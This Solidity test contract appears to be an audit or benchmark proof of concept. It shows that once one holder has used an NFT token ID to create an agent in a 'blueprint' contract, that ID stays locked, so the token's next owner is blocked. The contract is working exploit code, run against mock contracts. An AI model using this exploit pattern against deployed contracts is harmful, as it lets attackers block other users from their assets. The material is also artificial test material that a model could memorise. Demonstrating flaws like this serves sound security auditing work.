// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L00_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal alice = address(0xA11CE1);
    address internal bob = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(alice, 123);
        nft.mint(bob, 456);

        _attacker(alice);
        _victim(bob);
        _protocol(address(blueprint));

        // Before probe: Bob legitimately creates an agent with his NFT 456.
        bytes memory dataBefore = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            bytes32(uint256(1)),
            "proposal",
            address(0),
            "url",
            uint256(456)
        );
        vm.prank(bob);
        bool okBefore = _probe("createAgentWithNFT", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe should succeed");

        // Attack: Alice consumes NFT 123 by creating an agent.
        vm.prank(alice);
        blueprint.createAgentWithNFT(bytes32(uint256(2)), "proposal", address(0), "url", 123);

        // Simulate transfer of NFT 123 from Alice to Bob.
        nft.mint(bob, 123);

        // After probe: Bob, now owner of NFT 123, tries to use it and reverts.
        bytes memory dataAfter = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            bytes32(uint256(3)),
            "proposal",
            address(0),
            "url",
            uint256(123)
        );
        vm.prank(bob);
        bool okAfter = _probe("createAgentWithNFT", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe should revert due to locked token ID");
    }
}
